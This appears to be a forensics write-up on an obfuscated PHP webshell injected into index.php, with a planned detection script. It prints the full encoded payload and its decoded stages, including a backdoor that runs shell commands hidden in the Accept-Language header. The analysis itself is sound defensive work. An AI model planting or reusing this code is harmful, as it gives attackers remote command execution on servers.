# Webshell Forensics: Detecting an Obfuscated PHP Backdoor from a Partial Log Fragment

**Category:** Digital Forensics / Detection Engineering
**Tools:** Python, regex, manual deobfuscation

## Scenario

A web server was compromised. The attacker exploited a vulnerability to inject
PHP webshell code into `index.php` and used it to gain further access. The
malicious modification was later removed from the file, leaving only a partial
web server log entry containing a fragment of the base64-encoded payload.

;eval($o("aWYoZnVuY3Rpb25fZXhpc3RzKGNocigweDczKS5jaHIoMHg3OSkuY2hyKDB4NzMpLmNocigweDc0KS5jaHIoMHg2NSkuY2hyKDB4NkQpKSkge2ZpbGVfcHV0X2NvbnRlbnRzKCJpbmRleC5waHAiLCckbz1jaHIoMHg2MikuY2hyKDB4NjEpLmNocigweDczKS5jaHIoMHg2NSkuY2hyKDB4MzYpLmNocigweDM0KS5jaHIoMHg1RikuY2hyKDB4NjQpLmNocigweDY1KS5jaHIoMHg2MykuY2hyKDB4NkYpLmNocigweDY0KS5jaHIoMHg2NSk7ZXZhbCgkbygiYVdZb2FYTnpaWFFvSkY5VFJWSldSVkpiSjBoVVZGQmZRVU5EUlZCVVgweEJUa2RWUVVkRkoxMHBKaVp6ZFdKemRISW9KRjlUUlZKV1JWSmJKMGhVVkZCZlFVTkRSVkJVWDB4QlRrZFZRVWRGSjEwc01UUXNNeWs5UFQwaVlXOXlJaWw3SkdnOVkyaHlLREI0TnpNcExtTm9jaWd3ZURjNUtTNWphSElvTUhnM015a3VZMmh5S0RCNE56UXBMbU5vY2lnd2VEWTFLUzVqYUhJb01IZzJaQ2s3Skdnb1ltRnpaVFkwWDJSbFkyOWtaU2h6ZFdKemRISW9KRjlUUlZKV1JWSmJKMGhVVkZCZlFVTkRSVkJVWDB4QlRrZFZRVWRGSjEwc01UY3BLUzRpSURJK0pqRWlLVHQ5IikpOycsRklMRV9BUFBFTkQpO31lbHNlaWYoZnVuY3Rpb25fZXhpc3RzKGNocigweDcwKS5jaHIoMHg2MSkuY2hyKDB4NzMpLmNocigweDczKS5jaHIoMHg3NCkuY2hyKDB4NjgpLmNocigweDcyKS5jaHIoMHg3NSkpKXtmaWxlX3B1dF9jb250ZW50cygiaW5kZXgucGhwIiwnJG89Y2hyKDB4NjIpLmNocigweDYxKS5jaHIoMHg3MykuY2hyKDB4NjUpLmNocigweDM2KS5jaHIoMHgzNCkuY2hyKDB4NUYpLmNocigweDY0KS5jaHIoMHg2NSkuY2hyKDB4NjMpLmNocigweDZGKS5jaHIoMHg2NCkuY2hyKDB4NjUpO2V2YWwoJG8oImFXWW9hWE56WlhRb0pGOVRSVkpXUlZKYkowaFVWRkJmUVVORFJWQlVYMHhCVGtkVlFVZEZKMTBwSmlaemRXSnpkSElvSkY5VFJWSldSVkpiSjBoVVZGQmZRVU5EUlZCVVgweEJUa2RWUVVkRkoxMHNNVFFzTXlrOVBUMGlZVzl5SWlsN0pHZzlZMmh5S0RCNE56QXBMbU5vY2lnd2VEWXhLUzVqYUhJb01IZzNNeWt1WTJoeUtEQjROek1wTG1Ob2NpZ3dlRGMwS1M1amFISW9NSGcyT0NrdVkyaHlLREI0TnpJcExtTm9jaWd3ZURjMUtUc2thQ2hpWVhObE5qUmZaR1ZqYjJSbEtITjFZbk4wY2lna1gxTkZVbFpGVWxzblNGUlVVRjlCUTBORlVGUmZURUZPUjFWQlIwVW5YU3d4TnlrcExpSWdNajRtTVNJcE8zMD0iKSk7JyxGSUxFX0FQUEVORCk7fWVsc2VpZihmdW5jdGlvbl9leGlzdHMoY2hyKDB4NzMpLmNocigweDY4KS5jaHIoMHg2NSkuY2hyKDB4NkMpLmNocigweDZDKS5jaHIoMHg1RikuY2hyKDB4NjUpLmNocigweDc4KS5jaHIoMHg2NSkuY2hyKDB4NjMpKSl7ZmlsZV9wdXRfY29udGVudHMoImluZGV4LnBocCIsJyRvPWNocigweDYyKS5jaHIoMHg2MSkuY2hyKDB4NzMpLmNocigweDY1KS5jaHIoMHgzNikuY2hyKDB4MzQpLmNocigweDVGKS5jaHIoMHg2NCkuY2hyKDB4NjUpLmNocigweDYzKS5jaHIoMHg2RikuY2hyKDB4NjQpLmNocigweDY1KTtldmFsKCRvKCJhV1lvYVhOelpYUW9KRjlUUlZKV1JWSmJKMGhVVkZCZlFVTkRSVkJVWDB4QlRrZFZRVWRGSjEwcEppWnpkV0p6ZEhJb0pGOVRSVkpXUlZKYkowaFVWRkJmUVVORFJWQlVYMHhCVGtkVlFVZEZKMTBzTVRRc015azlQVDBpWVc5eUlpbDdKR2c5WTJoeUtEQjROek1wTG1Ob2NpZ3dlRFk0S1M1amFISW9NSGcyTlNrdVkyaHlLREI0TmtNcExtTm9jaWd3ZURaREtTNWphSElvTUhnMVJpa3VZMmh5S0RCNE5qVXBMbU5vY2lnd2VEYzRLUzVqYUhJb01IZzJOU2t1WTJoeUtEQjROak1wTzJWamFHOGthQ2hpWVhObE5qUmZaR1ZqYjJSbEtITjFZbk4wY2lna1gxTkZVbFpGVWxzblNGUlVVRjlCUTBORlVGUmZURUZPUjFWQlIwVW5YU3d4TnlrcExpSWdNajRtTVNJcE8zMD0iKSk7JyxGSUxFX0FQUEVORCk7fWVsc2VpZihmdW5jdGlvbl9leGlzdHMoY2hyKDB4NjUpLmNocigweDc4KS5jaHIoMHg2NSkuY2hyKDB4NjMpKSk="))

**Task:** Using the payload fragment recovered from the log, write a Python
script that scans all PHP files on a server for traces of the same
compromise, based on patterns derived from the malicious code — not exact
string matches.



## Decoded Payload

Decoding the base64 string revealed a
chain of `chr(0xNN)` concatenations used to obscure PHP function names
(`function_exists`, `file_put_contents`, `eval`) from static string
searches. Once resolved, the payload reduces to logic roughly equivalent to:

```php
if(function_exists(chr(0x73).chr(0x79).chr(0x73).chr(0x74).chr(0x65).chr(0x6D))) {			
file_put_contents("index.php",'$o=chr(0x62).chr(0x61).chr(0x73).chr(0x65).chr(0x36).chr(0x34).chr(0x5F).chr(0x64).chr(0x65).chr(0x63).chr(0x6F).chr(0x64).chr(0x65);eval($o("aWYoaXNzZXQoJF9TRVJWRVJbJ0hUVFBfQUNDRVBUX0xBTkdVQUdFJ10pJiZzdWJzdHIoJF9TRVJWRVJbJ0hUVFBfQUNDRVBUX0xBTkdVQUdFJ10sMTQsMyk9PT0iYW9yIil7JGg9Y2hyKDB4NzMpLmNocigweDc5KS5jaHIoMHg3MykuY2hyKDB4NzQpLmNocigweDY1KS5jaHIoMHg2ZCk7JGgoYmFzZTY0X2RlY29kZShzdWJzdHIoJF9TRVJWRVJbJ0hUVFBfQUNDRVBUX0xBTkdVQUdFJ10sMTcpKS4iIDI+JjEiKTt9"));',FILE_APPEND);
	
} elseif(function_exists(chr(0x70).chr(0x61).chr(0x73).chr(0x73).chr(0x74).chr(0x68).chr(0x72).chr(0x75))) {
file_put_contents("index.php",'$o=chr(0x62).chr(0x61).chr(0x73).chr(0x65).chr(0x36).chr(0x34).chr(0x5F).chr(0x64).chr(0x65).chr(0x63).chr(0x6F).chr(0x64).chr(0x65);eval($o("aWYoaXNzZXQoJF9TRVJWRVJbJ0hUVFBfQUNDRVBUX0xBTkdVQUdFJ10pJiZzdWJzdHIoJF9TRVJWRVJbJ0hUVFBfQUNDRVBUX0xBTkdVQUdFJ10sMTQsMyk9PT0iYW9yIil7JGg9Y2hyKDB4NzApLmNocigweDYxKS5jaHIoMHg3MykuY2hyKDB4NzMpLmNocigweDc0KS5jaHIoMHg2OCkuY2hyKDB4NzIpLmNocigweDc1KTskaChiYXNlNjRfZGVjb2RlKHN1YnN0cigkX1NFUlZFUlsnSFRUUF9BQ0NFUFRfTEFOR1VBR0UnXSwxNykpLiIgMj4mMSIpO30="));',FILE_APPEND);
	
} elseif(function_exists(chr(0x73).chr(0x68).chr(0x65).chr(0x6C).chr(0x6C).chr(0x5F).chr(0x65).chr(0x78).chr(0x65).chr(0x63))) {
file_put_contents("index.php",'$o=chr(0x62).chr(0x61).chr(0x73).chr(0x65).chr(0x36).chr(0x34).chr(0x5F).chr(0x64).chr(0x65).chr(0x63).chr(0x6F).chr(0x64).chr(0x65);eval($o("aWYoaXNzZXQoJF9TRVJWRVJbJ0hUVFBfQUNDRVBUX0xBTkdVQUdFJ10pJiZzdWJzdHIoJF9TRVJWRVJbJ0hUVFBfQUNDRVBUX0xBTkdVQUdFJ10sMTQsMyk9PT0iYW9yIil7JGg9Y2hyKDB4NzMpLmNocigweDY4KS5jaHIoMHg2NSkuY2hyKDB4NkMpLmNocigweDZDKS5jaHIoMHg1RikuY2hyKDB4NjUpLmNocigweDc4KS5jaHIoMHg2NSkuY2hyKDB4NjMpO2VjaG8kaChiYXNlNjRfZGVjb2RlKHN1YnN0cigkX1NFUlZFUlsnSFRUUF9BQ0NFUFRfTEFOR1VBR0UnXSwxNykpLiIgMj4mMSIpO30="));',FILE_APPEND);
	
} elseif(function_exists(chr(0x65).chr(0x78).chr(0x65).chr(0x63)))

    // ...
}
```

Each branch checks which command-execution function is available on the
target (`system`, `passthru`, `shell_exec`, `exec`) and appends a
correspondingly-tailored backdoor stage to `index.php`. Decoding one layer
further exposes the final payload:

```php
if (isset($_SERVER['HTTP_ACCEPT_LANGUAGE']) &&
    substr($_SERVER['HTTP_ACCEPT_LANGUAGE'], 14, 3) === "aor") {

    $h = chr(0x70).chr(0x61).chr(0x73).chr(0x73).chr(0x74).chr(0x68).chr(0x72).chr(0x75); // "passthru"
    $h(base64_decode(substr($_SERVER['HTTP_ACCEPT_LANGUAGE'], 17)) . " 2>&1");
}
```

## Attack Hypothesis

1. The attacker requests `index.php`.
2. On load, the injected code checks the `Accept-Language` HTTP header.
3. If the header contains the marker substring `"aor"` at a fixed offset,
   everything after it is treated as base64-encoded shell input.
4. That decoded string is passed to whichever execution function
   (`system`/`passthru`/`shell_exec`/`exec`) was confirmed available on the
   host, with output redirected via `2>&1`.
5. Command output is returned inline as part of the page response.

In short: by controlling a single HTTP header, an attacker with knowledge of
the marker string can execute arbitrary OS-level commands on the compromised
host, with results reflected directly back in the HTTP response — no
persistent shell file is needed beyond the one-time injection into
`index.php`.

## Detection Script

[`detect_webshell.py`](./detect_webshell.py) walks the filesystem, inspects
every `.php` file it finds, and unwraps the payload's nested base64 layers
recursively — rather than relying on a single exact-string match, since the
same obfuscation logic can be re-encoded arbitrarily many times.
 
The script is built around one outer pattern and a set of inner patterns,
each targeting a specific stage of the payload observed during the
investigation:
 
- **Outer pattern** — matches the generic `eval($x("<base64>"))` wrapper
  that kicks off every stage of the payload, regardless of what the
  dynamic function/variable name (`$x`) happens to be.
- **`function_exists` pattern** — matches `chr(0xNN)`-obfuscated calls to
  `function_exists()`, used to fingerprint which command-execution
  function is available on the host.
- **`file_put_contents` pattern** — matches the self-propagating stage
  that rewrites `index.php`, itself containing another nested
  `eval($x("<base64>"))` block.
- **`aor` pattern** — matches the `substr($_SERVER['HTTP_ACCEPT_LANGUAGE'], …) === "aor"`
  marker check that gates the backdoor.
- **`stdout` pattern** — matches the final `base64_decode(...) . " 2>&1"`
  construct used to execute the decoded command and capture its output.
**Recursion:** whenever a match contains an embedded base64 string, the
script decodes it and re-runs the same pattern set against the decoded
content. Since the payload is base64-wrapped several layers deep (outer
`eval` → `function_exists` dispatch → propagation stage → final `aor`/stdout
stage), a single pass would only ever see the outermost shell. Recursing
into each decoded layer is what lets the script fingerprint the payload
all the way down without needing to know the final decoded form in advance.
 
Every match — at any recursion depth — is logged with the file path and the
matched snippet, numbered sequentially, to `out.log`.

### Usage

```bash
python3 detect_webshell.py /path/to/webroot
```

## Key Takeaways

- Obfuscation via `chr()` concatenation is a reliable *structural* signal
  even when the resulting function/variable names change between samples —
  detection should target the obfuscation pattern, not the decoded strings.
- Using an HTTP request header as a covert command channel is a low-noise
  persistence technique: it leaves no obvious file artifacts beyond the
  initial injected snippet, and blends into normal request logging unless
  specifically inspected.
- Partial or corrupted log fragments are still useful — a single stray
  character broke direct decoding here, but didn't prevent recovering the
  full payload once identified.